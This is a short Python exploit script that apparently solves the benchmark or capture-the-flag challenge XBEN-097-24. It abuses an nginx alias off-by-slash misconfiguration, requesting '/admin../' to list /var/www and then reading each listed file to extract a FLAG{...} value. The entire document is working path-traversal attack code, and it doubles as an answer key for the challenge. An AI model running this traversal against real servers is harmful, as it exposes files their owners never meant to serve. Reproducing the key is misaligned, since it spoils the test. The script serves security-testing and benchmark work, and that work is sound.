# XBEN-097-24: nginx alias off-by-slash (location /admin -> alias /var/www/html/) lets /admin../ list and read /var/www.
import sys, re, http.client, urllib.parse
u = urllib.parse.urlparse(sys.argv[1])
def get(path):
    c = http.client.HTTPConnection(u.hostname, u.port or 80, timeout=10)
    c.request('GET', path)
    return c.getresponse().read().decode(errors='replace')
listing = get('/admin../')
for name in re.findall(r'href="([^"/][^"]*)"', listing):
    if name.endswith('/'):
        continue
    m = re.search(r'FLAG\{[^}]+\}', get('/admin../' + name))
    if m:
        print(m.group(0)); sys.exit(0)
sys.exit(1)
